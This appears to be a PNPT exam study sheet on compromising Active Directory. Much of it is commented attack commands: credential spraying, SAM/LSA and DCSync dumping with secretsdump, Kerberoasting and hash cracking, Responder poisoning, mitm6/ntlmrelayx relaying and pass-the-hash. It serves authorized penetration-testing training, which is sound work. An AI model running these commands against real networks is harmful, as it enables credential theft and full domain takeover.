# Active Directory attack chain (the exam core)

The PNPT's internal goal: from any internal position to Domain Admin and a **DC sync**
(`secretsdump.py` from a DA account or the DC machine account) as final proof.

## First position on the internal network

```bash
sudo ip route add ROUTED_SUBNET via FOOTHOLD_IP   # if routing through the foothold
sudo nmap -sn SUBNET/MASK -oA internal-ping      # host discovery first
```

## AD enumeration

### NetExec (successor of CrackMapExec) — the workhorse

```bash
netexec smb SUBNET/MASK -u USER_LIST -p PASSWORD --continue-on-success
# why: validate creds / spray across SMB on the whole subnet; (Pwn3d!) = local admin too
netexec smb TARGET_IP --users --shares    # with valid creds: user & share enumeration
netexec smb TARGET_IP --sam --lsa         # dump local SAM/LSA if user is local admin
netexec winrm TARGET_IP -u USER -p PASS   # check WinRM access -> evil-winrm shell
netexec ldap TARGET_IP -u USER -p PASS --users  # LDAP user enumeration
```

- **Look for:** `(Pwn3d!)` next to a host = the user is local admin there → go dump
  that box ([privesc.md](privesc.md) or straight `secretsdump.py` if DA).

### BloodHound (attack path mapping)

```bash
bloodhound-python -u USER -p PASS -d DOMAIN -dc DC_HOSTNAME -c All -o bh/
# why: collects AD relationships (who can do what to whom) into JSON for BloodHound
# then: open BloodHound GUI, drag the zip in, run "Shortest Path to Domain Admin"
```

- **Look for:** shortest paths from your current user to Domain Admins — a
  `GenericAll`, `WriteDacl`, `MemberOf` chain, unconstrained delegation, GPO links.
- **Decision:** the shortest path is the exam's intended route; follow it step by step
  and screenshot each hop. No path → check for
  [local attack techniques](#local-attacks-no-valid-creds) to harvest creds first.

### Kerberoasting / AS-REP roasting (when you have a valid domain user)

```bash
GetUserSPNs.py DOMAIN/USER:PASSWORD -dc-ip DC_IP -request -outputfile kerb.txt
# why: request service tickets for accounts with SPNs; their hashes are crackable offline
GetNPUsers.py DOMAIN/ -usersfile USER_LIST -no-pass -dc-ip DC_IP -format hashcat
# why: accounts with "Do not require Kerberos preauth" give hashes with no creds at all
hashcat -m 13100 kerb.txt /usr/share/wordlists/rockyou.txt --force
# why: 13100 = Kerberoast TGSREP RC4; AS-REP is 18200
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt --force
```

- **Look for:** cracked service-account passwords → `netexec smb` them across the
  subnet; service accounts often have sensitive SPN rights or are local admins.
- **Verify modes:** `hashcat --example-hashes | grep -A1 13100` if unsure.

## Local attacks (no valid creds)

### Responder — LLMNR/NBT-NS poisoning (very common entry point)

```bash
sudo responder -I VPN_OR_FOOTHOLD_IFACE -dwv
# why: answers LLMNR/NBT-NS name-resolution requests on the local segment and
# captures NTLMv2 hashes from any host that mis-resolves a share/printer name
```

- **Look for:** `SMB NTLMv2-SSP Hash` lines; save them and crack:

```bash
hashcat -m 5600 hashes.txt /usr/share/wordlists/rockyou.txt --force
# why: 5600 = NetNTLMv2; cracked plaintext -> netexec spray across the subnet
```

### mitm6 + ntlmrelayx (when SMB signing is disabled)

```bash
sudo mitm6 -d TARGET_DOMAIN -i VPN_OR_FOOTHOLD_IFACE
# why: take over DHCPv6/DNS for Windows hosts so they send auth to your relay
# in a second terminal:
sudo ntlmrelayx.py -6 -t smb://TARGETS -smb2support -wh DC_HOSTNAME
```

- **Look for:** relayed sessions where the victim user is local admin (ntlmrelayx
  dumps SAM); `--delegate-access` / `--escalate-user` paths when LDAP relay works.

## Lateral movement / DA escalation

- **Imagem proxy → generic pattern:** once creds give local admin on a box:

```bash
secretsdump.py DOMAIN/USER@TARGET_IP -hashes aad3b435b51404ee:NT_HASH
# why: dump SAM + LSA secrets + cached creds; look for a DA logon on that box
psexec.py DOMAIN/USER@TARGET_IP -hashes :NT_HASH   # or wmiexec.py / smbexec.py
evil-winrm -i TARGET_IP -u USER -p PASS            # if WinRM is open
```

- **Look for in secretsdump output:** `Administrator`, machine accounts (can be used
  with pass-the-hash), any account in Domain Admins.
- **Final proof:** from a DA account, run a DC sync and screenshot it:

```bash
secretsdump.py DOMAIN/DA_USER@DC_IP -just-dc
# why: a successful DCSync against the DC is the exam's proof of compromise
```

## What "good" looks like

Every hop should be screenshotable as: command, output, why it worked. If a step
cannot be explained in one sentence, slow down — the debrief will ask about it.
Mimikatz (`sekurlsa::logonpasswords`), Rubeus, PowerView are alternates when on-box
via `psexec.py` etc.; the Impacket-from-Kali route above is preferred for clean
screenshots.
